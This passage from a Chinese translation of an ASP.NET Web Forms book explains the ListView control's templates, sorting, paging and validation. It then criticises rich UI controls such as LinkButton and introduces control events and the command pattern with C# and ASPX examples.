与所有控件事件一样，重要的是要记住，`FormView` 定义的事件仅在表单提交给应用程序时触发，并且如果使用客户端 JavaScript 进行更改，则不会收到实时更新。我们将在第 38 章中更详细地探讨丰富的 UI 控件时，回到控件事件的主题。

### 使用 ListView 控件

`ListView` 控件类似于我们在第 36 章中描述的 `Repeater` 控件，但增强了支持编辑、排序和分组数据的功能。我们创建了一个名为 `ListV.aspx` 的 Web 窗体来演示 `ListView` 控件，首先定义代码隐藏类，如清单 37-9 所示。

![image](img/sq.jpg) **注意** ASP.NET 框架包含另一个名为 `DataList` 的内置数据控件，它与 `ListView` 类似，但灵活性较差。`ListView` 控件已取代 `DataList`，本书不介绍它。

***清单 37-9***. `ListV.aspx.cs` 文件的内容

```csharp
using System.Linq;
using Data.Models;
using Data.Models.
```



```csharp
namespace Data {
    public partial class ListV : System.Web.UI.Page {
        public IQueryable<Product> GetProducts() {
            return new Repository().Products.AsQueryable<Product>();
        }

        public void UpdateProduct(int? productID) {
            Repository repo = new Repository();
            Product product = repo.Products
                .Where(p => p.ProductID == productID).FirstOrDefault();
            if (product != null && TryUpdateModel<Product>(product)) {
                repo.SaveProduct(product);
            }
        }
    }
}
```

我们只需实现所需的数据方法，为保持示例简洁，这里仅实现了 `GetProducts` 和 `UpdateProduct` 方法。（这些方法的实现与上一个示例相比没有变化，数据操作方式也与 `FormView` 控件完全相同。）实际上，既然你已经理解了这些数据方法的工作原理，我们将忽略它们，专注于启动并运行基本 `ListView` 功能所需的标记。

### 使用基本 ListView 功能

在清单 37-10 中，你可以看到 `ListV.aspx` Web 窗体中用于声明和配置 `ListView` 控件的标记。

***清单 37-10***。`ListV.aspx` 文件的内容

```aspx-cs
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="ListV.aspx.cs" Inherits="Data.ListV" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <link rel="stylesheet" href="Styles.css" />
</head>
<body>
<form id="form1" runat="server">
    <asp:ListView ID="lv" runat="server"
        ItemType="Data.Models.Product" SelectMethod="GetProducts"
        UpdateMethod="UpdateProduct" DataKeyNames="ProductID">
        <LayoutTemplate>
            <table class="listViewTable">
                <tr><th>ID</th><th>名称</th><th>类别</th><th>价格</th></tr>
                <tr id="itemPlaceholder" runat="server"/>
            </table>
        </LayoutTemplate>
        <ItemTemplate>
            <tr>
                <td><%# Item.ProductID %></td>
                <td><%# Item.Name %></td>
                <td><%# Item.Category %></td>
                <td class="price"><%# Item.Price.ToString("F2") %></td>
                <td>
                    <asp:Button CommandName="Edit" Text="编辑" runat="server" />
                </td>
            </tr>
        </ItemTemplate>
        <EditItemTemplate>
            <tr>
                <td><%# Item.ProductID %></td>
                <td><input id="name" runat="server" value="<%# BindItem.Name %>" /></td>
                <td>
                 <input id="category" runat="server" value="<%# BindItem.Category %>" />
                </td>
                <td>
                    <input id="price" runat="server" value="<%# BindItem.Price %>" />
                </td>
                <td>
                    <asp:Button CommandName="Update" Text="保存" runat="server" />
                    <asp:Button CommandName="Cancel" Text="取消" runat="server" />
                </td>
            </tr>
        </EditItemTemplate>
    </asp:ListView>
</form>
</body>
</html>
```

这与 `FormView` 控件有很多共同之处（当然，这也是我们如此详细讲解 `FormView` 控件的原因，因为它是我们接触的第一个支持编辑的数据控件）。在接下来的章节中，我们将分解标记，并解释使用 `ListView` 控件与使用 `FormView` 控件的对比。

#### 声明控件

声明控件时，我们使用标准属性来指定数据对象类型和数据方法。我们只允许用户查看和编辑数据，因此只需设置 `SelectMethod` 和 `UpdateMethod` 属性，如下所示：

```aspx-cs
...
<asp:ListView ID="lv" runat="server" ItemType="Data.Models.Product"
    SelectMethod="GetProducts" UpdateMethod="UpdateProduct" DataKeyNames="ProductID">
...
```

我们使用 `ItemType` 属性告诉控件我们将处理 `Product` 类，并使用 `DataKeyNames` 指定 `ProductID` 属性唯一标识我们的数据对象。

#### 定义模板

`ListView` 控件在其操作的每个方面都使用模板，我们在表 37-11 中描述了支持的模板。

表 37-11. `ListView` 控件支持的模板

| 名称 | 描述 |
| --- | --- |
| `AlternatingItemTemplate` | 用于交替数据对象。此模板的工作方式与我们在第 36 章中描述的 `Repeater` 控件支持的 `AlternatingItemTemplate` 相同。 |
| `EditItemTemplate` | 在编辑数据对象时使用。 |
| `EmptyDataTemplate` | 当 `SelectMethod` 属性指定的方法未返回数据对象时使用。 |
| `EmptyItemTemplate` | 当数据以组形式显示且数据不足以正确布局内容时使用。 |
| `GroupSeparatorTemplate` | 用于分隔项目组。 |
| `GroupTemplate` | 用于显示数据组。 |
| `InsertItemTemplate` | 在创建数据项时使用。 |
| `ItemSeparatorTemplate` | 用于在数据项之间添加内容。 |
| `ItemTemplate` | 用于显示数据项。 |
| `LayoutTemplate` | 用于定义控件呈现的外部结构。 |
| `SelectedItemTemplate` | 用于显示选中的项目。 |

在 `ListView` 的初始演示中，我们定义了三个模板——`LayoutTemplate`、`ItemTemplate` 和 `EditItemTemplate`。`ListView` 控件不会定义包含其内容的外部元素；相反，我们使用 `LayoutTemplate` 创建所需的布局，指定 `ListView` 控件应为从代码隐藏类检索的每个数据对象添加内容的位置。你可以使用任何适合数据的布局，但最常用的布局是表格形式，因此我们使用 `LayoutTemplate` 定义了一个 `table`，如下所示：

```aspx-cs
...
<LayoutTemplate>
    <table class="listViewTable">
        <tr><th>ID</th><th>名称</th><th>类别</th><th>价格</th></tr>
        <tr id="itemPlaceholder" runat="server"/>
    </table>
</LayoutTemplate>
...
```

我们的模板很简单。我们将使用 `table` 每行显示一个数据项，因此定义了一行 `th` 元素作为列标题。我们需要告诉 `ListView` 控件数据对象的元素应插入何处，通过添加一个 `id` 属性设置为 `itemPlaceholder` 的占位符元素来实现。

![image](img/sq.jpg) **提示** 你可以通过声明控件时设置 `ItemPlaceholderID` 属性，更改 `ListView` 控件在 `LayoutTable` 中查找的 `id` 值。

占位符元素会被移除，并替换为 `ItemTemplate` 的实例，这就是 `ListView` 控件与 `Repeater` 相似的原因。以下是我们的 `ItemTemplate`：

```aspx-cs
...
<ItemTemplate>
    <tr>
        <td><%# Item.ProductID %></td>
        <td><%# Item.Name %></td>
        <td><%# Item.Category %></td>
        <td class="price"><%# Item.Price.ToString("F2") %></td>
        <td>
            <asp:Button CommandName="Edit" Text="编辑" runat="server" />
        </td>
    </tr>
</ItemTemplate>
...
```

我们的模板生成一个 `tr` 元素，其中包含一个 `td` 元素，用于显示我们希望向用户展示的每个属性——由于这些是只读值，我们在数据绑定代码块中使用了 `Item`。



`ListView`控件支持我们在描述`FormView`控件时展示过的相同命令模式，因此我们添加了一个`Button`元素，其`CommandName`属性设置为`Edit`，以便将控件切换到编辑模式，允许用户编辑特定的数据对象。（`ListView`控件使用我们在表 37-8 中展示的`CommandName`值集合来管理编辑操作。）我们定义的最后一个模板是`EditItemTemplate`，当用户点击由`ItemTemplate`渲染的某个“编辑”按钮时，该模板将会显示：

```
... <EditItemTemplate>
    <tr>
        <td><%# Item.ProductID %></td>
        <td><input id="name" runat="server" value="<%# BindItem.Name %>" /></td>
        <td><input id="category" runat="server" value="<%# BindItem.Category %>" /></td>
        <td><input id="price" runat="server" value="<%# BindItem.Price %>" /></td>
        <td>
            <asp:Button CommandName="Update" Text="Save" runat="server" />
            <asp:Button CommandName="Cancel" Text="Cancel" runat="server" />
        </td>
    </tr>
</EditItemTemplate> ...
```

我们使用`EditItemTemplate`创建了与`ItemTemplate`中相同的表格行结构，但使用了`input`元素，允许用户编辑部分数据对象属性。在这个例子中，我们想演示可以在同一个模板中混合使用单向和双向数据绑定，可以看到我们使用了`Item`绑定来显示`ProductID`值，并对其他值使用了`BindItem`绑定。通过混合静态值和可编辑值，我们能够允许用户仅编辑部分属性，同时保持 HTML 布局的一致性。

我们还添加了配置了`Update`和`Cancel CommandName`值的`Button`元素。如表 37-8 所述，这些按钮将应用更新或取消操作，并将用户返回到数据的只读视图。您可以通过启动应用程序并请求`ListV.aspx` Web 窗体来查看所有组件如何协同工作。您将看到一个数据值表格，点击其中一个“编辑”按钮将允许您更改除唯一 ID 之外的任何数据值，如图 37-5 所示。

![9781430242543_Fig37-05.jpg](img/9781430242543_Fig37-05.jpg)

图 37-5. 使用`ListView`控件显示和编辑数据

#### 使用`ListView`控件对数据进行排序

`ListView`控件可用于对其显示的数据进行排序，该功能通过我们一直用于控制编辑的命令模式来管理。在清单 37-11 中，您可以看到我们如何更改`LayoutTemplate`，为`ListV.aspx` Web 窗体中`table`元素的标题行添加排序控件。

***清单 37-11***. 向`ListV.aspx`文件添加排序支持

```
... <LayoutTemplate>
  <table class="listViewTable">
    <tr>
      <th>
        <asp:LinkButton CommandName="Sort" CommandArgument="ProductID" Text="ID"
          runat="server"/>
      </th>
      <th>
        <asp:LinkButton CommandName="Sort" CommandArgument="Name" Text="Name"
          runat="server"/>
      </th>
      <th>Category</th>
      <th>
        <asp:LinkButton CommandName="Sort" CommandArgument="Price" Text="Price"
          runat="server"/>
      </th>
    </tr>
    <tr id="itemPlaceholder" runat="server"/>
  </table>
</LayoutTemplate> ...
```

我们向三列添加了`LinkButton`控件，以便用户可以根据`ProductID`、`Name`和`Price`属性的值对数据进行排序。我们保留了`Category`列不可排序，以演示不必对所有属性应用排序。

`LinkButton`控件与`Button`类似，但它会创建一个`a`元素和一些 JavaScript 代码，当点击链接时提交表单。要启用排序，我们将`CommandName`属性设置为`Sort`，并将`CommandArgument`设置为数据将按其排序的属性的名称。您可以通过启动应用程序并请求`FormV.aspx` Web 窗体来查看效果，如图 37-6 所示。点击其中一个链接将按该属性对数据进行排序，再次点击该链接将以相反方向排序。

![9781430242543_Fig37-06.jpg](img/9781430242543_Fig37-06.jpg)

图 37-6. 在`ListView`控件中按`Name`属性对数据进行排序

![image](img/sq.jpg) **提示** 提供一个让用户将数据排序回原始顺序的功能总是一个好主意，其原则是所有用户交互都应该是可逆的。对我们来说，这意味着确保用户能够按`ProductID`属性排序，因为这是代码隐藏类返回数据的自然顺序。如果您的存储库没有自然的数据排序，您应该在检索数据时显式地对数据进行排序。

#### 数据分页

默认情况下，`ListView`将显示从数据方法接收到的所有项目，这对于大型数据集来说可能是个问题。`ListView`控件支持以行形式显示数据，并允许用户翻页浏览。在清单 37-12 中，您可以看到我们如何向`ListV.aspx`文件中定义的`LayoutTemplate`添加分页功能。

***清单 37-12***. 向`ListV.aspx`文件添加分页功能

```
... <LayoutTemplate>
    <table class="listViewTable">
        <tr>
            <th><asp:LinkButton CommandName="Sort" CommandArgument="ProductID" Text="ID"
                runat="server"/></th>
            <th><asp:LinkButton CommandName="Sort" CommandArgument="Name" Text="Name"
                runat="server"/></th>
            <th>Category</th>
            <th><asp:LinkButton CommandName="Sort" CommandArgument="Price" Text="Price"
                runat="server"/></th>
        </tr>
        <tr id="itemPlaceholder" runat="server"/>
        <tr>
            <td colspan="5">
                <asp:DataPager PageSize="4" runat="server">
                    <Fields>
                        <asp:NextPreviousPagerField ButtonType="Button"
                            ShowFirstPageButton="true" ShowPreviousPageButton="true"
                            ShowNextPageButton="false" ShowLastPageButton="false"/>
                        <asp:NumericPagerField />
                        <asp:NextPreviousPagerField ButtonType="Button"
                            ShowLastPageButton="true" ShowNextPageButton="true"
                            ShowFirstPageButton="false" ShowPreviousPageButton="false"/>
                    </Fields>
                </asp:DataPager>
            </td>
        </tr>
    </table>
</LayoutTemplate> ...
```

`ListView`控件中的分页需要使用`DataPager`控件，这是一种可追溯到 ASP.NET 2.0 的设计风格。在那个时代，有很多特定任务的控件隐藏了其生成的底层 HTML 元素，其中一些控件至今仍在使用。

我们使用`PageSize`属性设置每页显示的项目数量，并使用`Fields`元素定义我们想要提供给用户执行分页的控件。`NextPreviousPagerField`控件可以生成“首页”、“上一页”、“下一页”和“末页”按钮，我们通过设置`ShowFirstPageButton`、`ShowPreviousPageButton`、`ShowNextPageButton`和`ShowLastPageButton`属性来指定需要哪些按钮。



`NumericPageField`生成一系列支持 JavaScript 的`a`元素，允许用户直接导航到特定页面。在此列表中，我们使用这些控件提供了`First`和`Previous`按钮，后跟一系列编号链接，再后跟`Next`和`Last`按钮（单个`NextPreviousPagerField`实例会生成多个`button`元素）。

![image](img/sq.jpg)

**提示**：将分页应用于`ListView`控件时请务必小心，因为您隐式假设了用户可用于查看数据的屏幕空间量。我们两人都使用非常大的显示器，当屏幕空间被忽略，而我们不得不在非常小的数据窗口中无休止地翻页时，会令人沮丧。如果确实使用分页，请确保允许用户调整每页显示的项目数量，并且理想情况下，允许完全禁用分页，以便在单个列表中查看所有数据。

您可以通过启动应用程序并请求`ListV.aspx` Web 窗体来查看效果，如图 37-7 所示。数据以每页四个项目的方式显示——这对于实际项目来说太小了，但足以用于我们的示例。

![9781430242543_Fig37-07.jpg](img/9781430242543_Fig37-07.jpg)

图 37-7. 使用`DataPager`在`ListView`控件中对数据进行分页

### 理解`ListView`事件

`ListView`控件定义了一系列事件，这些事件因用户交互而触发，如表 37-12 所述。

表 37-12. `FormView`控件定义的事件

| 名称 | 描述 |
| --- | --- |
| `ItemCancelling` | 当数据操作被取消时触发。 |
| `ItemCreated` | 当项目的模板被实例化时触发。 |
| `ItemDeleting` `ItemDeleted` | 在项目被删除之前和之后触发。可以通过将传递给`ItemDeleting`处理方法的`ListViewCancelEventArgs`对象的`Cancel`属性设置为`true`来取消操作。 |
| `ItemEditing` | 当请求编辑操作时触发。可以通过将传递给处理程序的`ListViewEditEventArgs`对象的`Cancel`属性设置为`true`来阻止切换到编辑模式。 |
| `ItemInserting` `ItemInserted` | 在项目被创建之前和之后触发。可以通过将传递给`ItemDeleting`处理方法的`ListViewInsertEventArgs`对象的`Cancel`属性设置为`true`来取消操作。 |
| `ItemUpdating` `ItemUpdated` | 在项目被创建之前和之后触发。可以通过将传递给`ItemDeleting`处理方法的`ListViewUpdateEventArgs`对象的`Cancel`属性设置为`true`来取消操作。 |
| `LayoutCreated` | 当布局模板被实例化时触发。 |
| `Sorting` `Sorted` | 在数据排序之前和之后触发。可以通过将传递给`ItemDeleting`处理方法的`ListViewSortEventArgs`对象的`Cancel`属性设置为`true`来取消排序。 |

### 综合运用

我们最喜欢 ASP.NET 4.5 的功能之一是模型绑定被引入 Web Forms，这已在 ASP.NET MVC 中存在了一段时间。由于我们在示例中使用了模型绑定来创建用于操作数据存储库的`Product`对象，因此我们可以使用第 34 章中描述的技术来验证用户输入。作为一个简单的演示，在清单 37-13 中，您可以看到我们如何在`ListV.aspx` Web 窗体的`ListView`控件的`EditItemTemplate`中添加了一个`ValidationSummary`控件。

**清单 37-13**. 向`ListV.aspx`文件添加`ValidationSummary`控件

```
...
<EditItemTemplate>
    <tr>
        <td class="error" colspan="5">
            <asp:ValidationSummary
                DisplayMode="SingleParagraph"
                runat="server" />
        </td>
    </tr>
    <tr>
        <td><%# Item.ProductID %></td>
        <td><input id="name" runat="server" value="<%# BindItem.Name %>" /></td>
        <td>
            <input id="category" runat="server" value="<%# BindItem.Category %>" />
        </td>
        <td>
            <input id="price" runat="server" value="<%# BindItem.Price %>" />
        </td>
        <td>
            <asp:Button CommandName="Update" Text="Save" runat="server" />
            <asp:Button CommandName="Cancel" Text="Cancel" runat="server" />
        </td>
    </tr>
</EditItemTemplate>
...
```

通过这个简单的添加，我们能够显示用户在更新数据对象时提供的数据的验证消息。要查看效果，请启动应用程序，请求`ListV.aspx` Web 窗体，然后点击某个数据对象的“编辑”按钮。在“价格”字段中输入一个非数字值，然后点击“保存”按钮，您将看到如图 37-8 所示的警告。

![9781430242543_Fig37-08.jpg](img/9781430242543_Fig37-08.jpg)

图 37-8. 在`ListView`控件中使用模型绑定执行数据验证

这是一个简单的示例，但它演示了 ASP.NET Framework 中的一些核心功能如何贯穿始终，并可以在整个应用程序中一致地应用。

### 总结

在本章中，我们向您展示了`FormView`和`ListView`数据控件，它们能够创建、删除和编辑数据对象。我们使用`FormView`控件深入解释了数据操作是如何管理的，以及如何使用不同的模板来表示不同的控件模式。`FormView`控件遵循的基本模式也由`ListView`控件实现，您将在第 38 章中再次看到它，届时我们将完成对数据控件的描述。

# 第 38 章

![image](img/frontdot.jpg)

## 其他 ASP.NET 控件

在本章中，我们结束了对 ASP.NET 控件的介绍。我们向您展示富 UI 控件如何工作，并描述一些可能有用但不太适合其他控件章节的控件。

### 准备示例应用程序

对于本章，我们使用 Visual Studio 的`ASP.NET Empty Web Application`项目模板创建了一个名为`OtherControls`的新项目。我们将在本章中逐步向项目添加内容。

### 使用富 UI 控件

在本书中，我们一直非常明确地表示我们不喜欢富 UI 控件。*我们*不使用它们，我们认为*您*也不应该使用它们，并且我们相信它们与能够产生健壮、可维护和可测试的 Web Forms 应用程序的开发风格背道而驰。

富 UI 控件源于微软的目标，即让 Web 开发尽可能类似于桌面开发——这是微软在 ASP.NET 1.0 版本发布时积极推行的那种“拥抱、扩展、再消灭”的行为。微软已经改变，Web 应用程序开发也已经改变，这使得富 UI 控件有些无所适从。

富 UI 控件并非一无是处。经验较少的开发人员可以使用它们来创建基本的 Web 应用程序，而无需详细了解 HTML 和 CSS。只要您对使用富 UI 控件的长期影响做出了明智的决定，这是完全可以接受的。如果您的主要工作是桌面开发，但需要快速发布一个简单的 Web 应用程序，那么富 UI 控件将让您利用桌面经验，而无需学习 HTML 和 CSS 的真正工作原理。



这就是我们对富 UI 控件所能给出的全部正面评价：如果你需要构建一个简单的 Web 应用程序，但又没有时间弄清楚如何正确地实现它，并且预计未来也不需要花费太多时间维护它，那么它们是可以接受的。如果你所处的并非这种情况，那么你应该谨慎使用富 UI 控件。

为了演示富 UI 控件的工作原理及其带来的问题，我们创建了一个名为 `Default.aspx` 的 Web 表单，其内容见代码清单 38-1。

***代码清单 38-1***。`Default.aspx` 文件的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="OtherControls.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px;}
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <div>
            <span id="result" runat="server">0</span> clicks
        </div>
        <div>
            <asp:LinkButton ID="lButton" runat="server" OnClick="HandleClick"
                CommandName="Click" CommandArgument="Submit" Text="Click Me"
                Font-Underline="false" ForeColor="Red" BackColor="LightGray"
                BorderStyle="Solid"/>
        </div>
    </form>
</body>
</html>
```

这个 Web 表单包含一个服务器端 `span` 元素和一个 `LinkButton` 控件，我们稍后将对其进行描述。在代码清单 38-2 中，你可以看到代码隐藏文件的内容。

***代码清单 38-2***。`Default.aspx.cs` 代码隐藏文件的内容

```
using System;

namespace OtherControls {
    public partial class Default : System.Web.UI.Page {

        protected void HandleClick(object src, EventArgs args) {
            result.InnerText = (int.Parse(result.InnerText) + 1).ToString();
        }
    }
}
```

只需启动应用程序即可测试 `Default.aspx` Web 表单。你将看到一个简单的文本计数器和按钮。单击按钮会将表单提交到服务器并递增计数器，如图 38-1 所示。

![9781430242543_Fig38-01.jpg](img/9781430242543_Fig38-01.jpg)

图 38-1。`Default.aspx` Web 表单渲染的 HTML

`LinkButton` 控件清晰地展示了我们认为富 UI 控件存在的问题。我们将在后续章节中详细分析这些问题，但我们对其根本上的不喜源于这样一个事实：Web 应用程序开发与桌面开发并不相同。试图将它们等同对待，会导致应用程序实现不佳，难以测试且难以维护。

![image](img/sq.jpg) **注意** 如果你想使用我们在第 37 章中描述的复杂数据控件，就无法避免使用富 UI 控件。这些控件依赖于实现命令模式的元素，我们将在本章后面部分对此进行描述。

### 富 UI 控件是不必要的抽象

我们的第一个问题是，富 UI 控件抽象掉了它们所生成的底层 HTML 元素。我们认为，对于 Web 应用程序的开发者来说，明确选择发送给客户端的元素非常重要，因为浏览器，尤其是移动浏览器，会以不寻常的方式显示某些元素和样式。这个问题随着 HTML 和 CSS 标准的成熟而时好时坏。目前，标准的遵循度较低，因为 HTML5 和 CSS 3 增加了大量新特性，这些特性尚未稳定到能够被一致处理的程度。（在第 33 章中，当我们为 `input` 元素使用新的 `range` 类型时，你就已经看到了这一点。大多数浏览器还不能正确支持这种 `input` 元素。）

有些富 UI 控件仅仅是一个不增加价值的抽象层——例如，要创建一个 `input` 元素，你必须在五种不同的控件之间做出选择：`Button`、`CheckBox`、`HiddenField`、`ImageButton` 和 `RadioButton`。如果你想生成多个元素，则必须在我们在第 36 章中描述的数据控件之间做出选择：`CheckBoxList`、`DropDownList`、`ListBox`、`RadioButtonList`。我们认为，你应该花时间理解 `input` 元素的工作原理，并直接使用它，无论是作为文本控件还是服务器端控件（如第 33 章所述）。为了调试客户端问题或编写客户端 JavaScript 代码，你都必须了解底层元素，所以请花时间掌握你的 Web 应用程序所使用的 HTML。

### 富 UI 控件修改元素行为

`LinkButton` 渲染一个 `a` 元素，以创建一个行为类似按钮的链接，该链接会将表单提交到服务器。但是，`a` 元素默认不支持这种行为，因此 `LinkButton` 控件还会插入一些 JavaScript 代码，用于响应链接被点击的事件，如下所示：

```
<script type="text/javascript">
//<![CDATA[
var theForm = document.forms['form1'];
if (!theForm) {
    theForm = document.form1;
}
function __doPostBack(eventTarget, eventArgument) {
    if (!theForm.onsubmit || (theForm.onsubmit() != false))
        theForm.__EVENTTARGET.value = eventTarget;
        theForm.__EVENTARGUMENT.value = eventArgument;
        theForm.submit();
    }
}
//]]>
</script>
```

这段代码通过 `href` 属性附加到 `a` 元素上，如下所示：

```
<a id="lButton"href="javascript:__doPostBack('lButton','')">    Click Me</a>
```

这段代码本身并不差，但我们可以通过直接使用 jQuery 并自行管理元素来做得更好。我们不赞同将 JavaScript 代码调用硬塞到 `a` 元素上的方式，而且我们很少遇到富 UI 控件添加的 JavaScript 代码与开发者其他地方添加的 JavaScript 代码发生冲突的情况。

### 富 UI 控件依赖 C# 事件

富 UI 控件使用 C# 事件来通知状态变化。你可以在 `Default.aspx.cs` 代码隐藏文件中看到一个示例，我们在其中处理了 `LinkButton` 被点击时触发的事件：

```
...
protected void HandleClick(object src, EventArgs args) {
    result.InnerText = (int.Parse(result.InnerText) + 1).ToString();
}
...
```

事件在桌面开发中很有用，因为代表用户界面控件的对象是长期存在的，而状态变化的唯一外部驱动因素是用户与单个控件的交互。Web 应用程序的情况并非如此，原因有二。首先，变化的驱动因素是 HTTP 请求的到来。其次，触发事件的对象并非长期存在。Web Forms 应用程序中最常见的问题之一，就是开发者假设控件对象及其处理事件的方法是持久存在的。但是，正如我们所解释的，控件对象在每个请求中都是重新创建的，状态只能通过我们在本书前面描述的状态机制之一（视图状态、会话状态等）来保留。我们更倾向于处理我们在第 16 章中描述的 `Page` 级别事件，并直接解释用户交互，而不是依赖控件事件，后者只是在幕后做着同样的事情。

### 富 UI 控件直接设置样式

我们最后的抱怨是，富 UI 控件定义的属性会导致 CSS 属性被直接设置到控件生成的 HTML 元素上。在 `Default.aspx` Web 表单中，我们在声明 `LinkButton` 控件时设置了其中几个属性：

```
...
```


<asp:LinkButton ID="lButton" runat="server" OnClick="HandleClick" CommandName="Click" CommandArgument="Submit" Text="Click Me" Font-Underline="false" ForeColor="Red" BackColor="LightGray" BorderStyle="Solid"/>

```
这些属性并不直接对应 CSS 属性名。相反，属性值会被解释以生成标准 CSS。以下是这些属性生成的 `style` 属性：
```

```html
<a id="lButton" href="javascript:__doPostBack('lButton','')" style="display:inline-block;color:Red;background-color:LightGrey;border-style:Solid;text-decoration:none;">Click Me</a>
```

近年来，Web 应用程序开发的趋势是在 `style` 元素中定义 CSS，而不是直接将 `style` 属性应用于元素。然而，为 `style` 元素创建选择器可能很困难，因为 Rich UI 控件生成的 HTML 元素并不总是显而易见的。不过，你可以通过使用 `CssClass` 控件属性为 HTML 元素添加一个 `class` 属性，并将其作为选择器的基础来解决这个问题。

### 选择 Rich UI 控件

有时你无法避免使用 Rich UI 控件——你可能正在维护旧代码，或者在使用数据控件中需要命令模式（我们稍后会描述）的模板。要确定你需要哪个控件可能很困难，因此在表 38-1 中，我们列出并描述了最常用的控件。

表 38-1. 常用的 Rich UI 控件

| 名称 | 描述 |
| --- | --- |
| `Button` | 创建一个 `type` 属性设置为 `submit` 的 `input` 元素 |
| `Calendar` | 使用 `table` 元素和 JavaScript 创建一个日期选择器 |
| `CheckBox` | 创建一个 `type` 属性设置为 `checkbox` 的 `input` 元素 |
| `HiddenField` | 创建一个 `type` 属性设置为 `hidden` 的 `input` 元素 |
| `HyperLink` | 创建一个 `a` 元素 |
| `Image` | 创建一个 `img` 元素 |
| `ImageButton` | 创建一个 `type` 属性设置为 `image` 的 `input` 元素 |
| `ImageMap` | 创建一个配置为图像映射的 `img` 元素 |
| `Label` | 创建一个 `label` 元素 |
| `LinkButton` | 创建一个 `a` 元素，并使用 JavaScript 在点击链接时提交表单 |
| `Panel` | 创建一个 `div` 元素 |
| `RadioButton` | 创建一个 `type` 属性设置为 `radio` 的 `input` 元素 |
| `Table` | 创建一个 `Table` 元素，其中行由 `TableRow` 控件表示，单元格由 `TableCell` 控件表示 |

我们不会演示这些控件，尽管我们会在后续章节中向你展示它们都支持的核心功能集。你可以在 `http://msdn.microsoft.com/en-us/library/x8k61whf(v=vs.100).aspx` 获取关于每个控件的详细信息。

### 理解核心 Rich UI 控件功能

Rich UI 控件定义了一组核心功能，试图重现桌面开发体验。我们将在后续章节中解释这些功能是什么以及它们如何工作。

#### 理解控件事件

Rich UI 控件使用事件来通知状态变化——这会让桌面开发者感到困惑，因为 ASP.NET 的控件事件模型与桌面版类似，但并不完全相同。

正如你在前几章中学到的，Web 应用程序是通过将状态应用于一系列无状态的 HTTP 请求来创建的。每次收到 HTTP 请求时，都会实例化一系列模块和处理程序来处理该请求。如果请求是针对 Web 表单的，那么会创建由 ASPX 文件和代码隐藏类组合而成的类实例，以及它所包含的所有控件的实例。

处理一个请求的控件类实例与处理下一个请求的实例不同，即使该请求来自同一个用户和同一个浏览器。每次都会创建一个新实例，并且第一个实例包含的任何数据都会丢失，除非应用了 ASP.NET 状态机制之一（例如视图状态或会话状态）。

如果你在声明控件时设置处理程序方法，你可以直接使用 `On<EventName>` 属性，就像我们在 `Default.aspx` Web 表单中声明的 `LinkButton` 控件那样。我们想为 `Click` 事件注册一个处理程序，因此我们将 `OnClick` 属性设置为代码隐藏处理程序方法的名称：

```aspx
<asp:LinkButton ID="lButton" runat="server" OnClick="HandleClick" CommandName="Click" CommandArgument="Submit" Text="Click Me" Font-Underline="false" ForeColor="Red" BackColor="LightGray" BorderStyle="Solid"/>
```

当 Web 表单和控件类被创建时，处理程序方法会为每个新请求进行配置。控件事件的处理程序方法遵循所有 C# 事件使用的相同模式：该方法接收一个作为事件源的 `object` 和一个包含事件详细信息的 `EventArgs` 对象。以下是来自 `Default.aspx.cs` 代码隐藏文件的处理程序方法实现：

```csharp
protected void HandleClick(object src, EventArgs args) {
    result.InnerText = (int.Parse(result.InnerText) + 1).ToString();
}
```

一个常见的错误是将事件源的某个引用存储为状态数据，并用它来检查后续请求中的事件是否源自同一个控件，如清单 38-3 所示。

**清单 38-3.** 在 `Default.aspx.cs` 文件中使用状态来检查同一个控件是否用于多个请求

```csharp
using System;
using System.Web.UI;

namespace OtherControls {
    public partial class Default : System.Web.UI.Page {

        protected void HandleClick(object src, EventArgs args) {
            Control prevControl = (Control)Session["myControl"];
            if (prevControl != null && src == prevControl) {
                result.InnerText = (int.Parse(result.InnerText) + 1).ToString();
            }
            Session["myControl"] = src;
        }
    }
}
```

这段代码的思路是，只有当 `LinkButton` 控件被点击两次后，我们才会更改计数器。由于每次点击都会生成一个新请求，我们存储触发事件处理程序方法的控件，并在下一个请求中进行比较。

问题在于，虽然事件可能源自同一个控件，但不会源自同一个实例，因为控件对象是为每个请求重新创建的。因此，比较总是会失败。如果你想执行跨请求的比较，必须使用控件 ID，因为这些 ID 是一致的，并且不依赖于特定的控件实例。在清单 38-4 中，你可以看到我们如何解决这个问题。

**清单 38-4.** 在 `Default.aspx.cs` 文件中使用控件 ID

```csharp
using System;
using System.Web.UI;

namespace OtherControls {
    public partial class Default : System.Web.UI.Page {

        protected void HandleClick(object src, EventArgs args) {
            string controlID = (string)Session["myControl"];
            if (controlID != null && ((Control)src).ID == controlID) {
                result.InnerText = (int.Parse(result.InnerText) + 1).ToString();
            }
            Session["myControl"] = ((Control)src).ID;
        }
    }
}
```

#### 理解控件命令

Rich UI 控件实现了桌面开发领域的一种常见模式，称为*命令模式*。这是一种容器控件能够响应其包含的控件的事件，而无需了解这些控件的方式。我们创建了一个名为 `Counter` 的类文件。



`Counter.cs` 用于演示命令模式解决的问题，如清单 38-5 所示。

***清单 38-5***. `Counter.cs` 文件的内容

```csharp
using System;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace OtherControls
{
    public class Counter : CompositeControl
    {
        private int counterValue;

        public Counter()
        {
            Init += (src, args) =>
            {
                Page.RegisterRequiresControlState(this);
            };
        }

        protected override bool OnBubbleEvent(object source, EventArgs args)
        {
            Button eventSource = source as Button;
            string action = eventSource == null ? string.Empty : eventSource.Text;
            if (action == "Up")
            {
                counterValue++;
                return true;
            }
            else if (action == "Down")
            {
                counterValue--;
                return true;
            }
            else
            {
                return false;
            }
        }

        protected override object SaveControlState()
        {
            return counterValue;
        }

        protected override void LoadControlState(object savedState)
        {
            counterValue = (int)(savedState ?? 0);
        }

        protected override void CreateChildControls()
        {
            TemplateItem tItem = new TemplateItem();
            UITemplate.InstantiateIn(tItem);
            tItem.DataBind();
            Controls.Add(tItem);
        }

        [TemplateContainer(typeof(TemplateItem))]
        public ITemplate UITemplate { get; set; }

        protected override void RenderContents(HtmlTextWriter writer)
        {
            writer.RenderBeginTag(HtmlTextWriterTag.Div);
            writer.Write("Counter value: {0}", counterValue);
            writer.RenderEndTag();
